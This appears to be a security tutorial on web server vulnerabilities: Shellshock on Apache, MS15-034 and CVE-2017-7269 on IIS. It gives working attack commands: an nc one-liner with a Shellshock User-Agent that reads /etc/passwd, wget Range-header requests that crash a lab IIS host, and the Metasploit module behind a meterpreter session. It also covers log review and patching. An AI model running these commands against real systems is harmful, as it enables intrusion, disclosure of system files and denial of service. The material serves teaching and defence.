# Vulnerabilities on Servers

In this section, the vulnerabilities on the server itself will be reviewed. For further information on the vulnerabilities, you can visit the below site:

http://www.cvedetails.com

## Apache Web Server

The vulnerability with the code CVE-2014-6271, which is called "Shellshock" for the Apache web server and is used to run commands remotely, will be discussed. Systems using `mod_cgi` and `mod_cgid` modules on Apache servers are affected by the vulnerability and bash versions 1.14 to 4.3 are affected.

The vulnerability can be exploited by modifying the `HTTP_USER_AGENT` environment variable to be malicious and targeting it to CGI scripts.

### Attack Sample

For the sample attack to be carried out, the script runs on the target that pulls the "uptime" and "kernel" information from the server.

With the following command, it is desired to read the "passwd" file of the destination address.

```bash
echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; echo \$(</etc/passwd)\r\nHost: TARGET_ADDRESS\r\nConnection: close\r\n\r\n" | nc TARGET_ADDRESS 80
```

When the HTTP header of the response is examined, the content of the "passwd" file is displayed.

The screenshot below shows that the user-agent header information has been changed and the request has been sent to the target.

<img width="773" height="286" alt="image" src="https://github.com/user-attachments/assets/c9ce3ada-0484-4d99-a9dc-10995b2b2d08" />

### Log Records

When the log records are examined, it is noteworthy that a HEAD request is sent to `/cgi-bin/status`.

<img width="772" height="39" alt="image" src="https://github.com/user-attachments/assets/49256979-0020-437e-ab5c-3827b2ee41c9" />

At the same time, the `/etc/passwd` section, which is sent with various parameters, stands out. Network traffic is inspected to display the returned response.

The request sent to the “cgi-bin/status” file is given in the screenshot below.

<img width="666" height="222" alt="image" src="https://github.com/user-attachments/assets/0d45f3e4-b260-4064-87a0-191e9ef49de4" />

Below is a screenshot of the response returned by the server to the requested request.

<img width="592" height="298" alt="image" src="https://github.com/user-attachments/assets/71383802-20ea-4f6d-8a0b-93999e359179" />

When the response is examined, it is seen that the server information has been disclosed.

### Protection Methods

Upgrade Bash to the current version.

The command to be used for this is;

```bash
sudo apt-get update && sudo apt-get install --only-upgrade bash
```

## Nginx Web Server

Looking at the security vulnerabilities found for the Nginx server, there is no critical vulnerability in 2010-2017.

<img width="750" height="874" alt="image" src="https://github.com/user-attachments/assets/e45b4a27-e6cc-44a1-94f1-33b09c7de6bc" />

<img width="588" height="232" alt="image" src="https://github.com/user-attachments/assets/305e4315-c68c-4c14-a3bb-bb5d8b985954" />

## IIS Web Server

In this section, two vulnerabilities will be mentioned. These are CVE-2017-7269 and MS15-034.

### MS15-034 Vulnerability

This vulnerability allows remote code execution when a specially crafted HTTP request is sent to the windows system.

**Vulnerable versions:** Machines with any version of IIS using HTTP.sys on Windows 7, Windows Server 2008 R2, Windows 8, Windows Server 2012, Windows 8.1, and Windows Server 2012 R2 operating systems.

When the target is scanned with nmap, it is seen that it is using Windows Vista, 2000 or 7 and also IIS 7.5 is active.

<img width="746" height="252" alt="image" src="https://github.com/user-attachments/assets/9ef194a0-8f25-4afc-895c-72d03b592939" />

<img width="803" height="96" alt="image" src="https://github.com/user-attachments/assets/7b895fd1-4178-4016-bab1-7f7367ba4c0f" />

In order to understand whether the related vulnerability is valid for the target, HTTP request with the "Range" header is sent to the target. The added range will be processed by the server.

```bash
wget --header="Range: bytes=0-18446744073709551615" http://192.168.10.169/welcome.png
```

The above command is entered and it is understood that the vulnerability exists due to the "416 Requested Range Not Satisfiable" output.

Then it is sent again by changing the Range and is under overload.

```bash
wget --header="Range: bytes=18-18446744073709551615" http://192.168.10.169/welcome.png
```

<img width="807" height="212" alt="image" src="https://github.com/user-attachments/assets/2b03e836-9289-4f83-b103-e506ef4b934f" />

<img width="645" height="478" alt="image" src="https://github.com/user-attachments/assets/adc0dcad-2bfd-494f-bc28-71a28039ed18" />

It is possible to get rid of the vulnerability associated with installing Windows updates.

### CVE-2017-7269 Vulnerability

CVE-2017-7269 vulnerability found on a machine running IIS 6.0 on Windows Server 2003 R2 will be discussed. The vulnerability is due to the buffer overflow attack of the ScStoragePathFromUrl function in the WebDAV service in IIS 6.0.

The vulnerability can be exploited by using the “iis_webdav_scstoragepathfromurl” exploit in Metasploit.

The screenshot of the settings made for the exploit is given below:

<img width="604" height="440" alt="image" src="https://github.com/user-attachments/assets/71da8dd5-d8ff-4e06-962f-7df221f23016" />

<img width="600" height="457" alt="image" src="https://github.com/user-attachments/assets/ee59b23a-4a3d-4efd-bf8a-889cd3600d69" />

The screenshot of the meterpreter session obtained as a result of exploiting the vulnerability is given above.
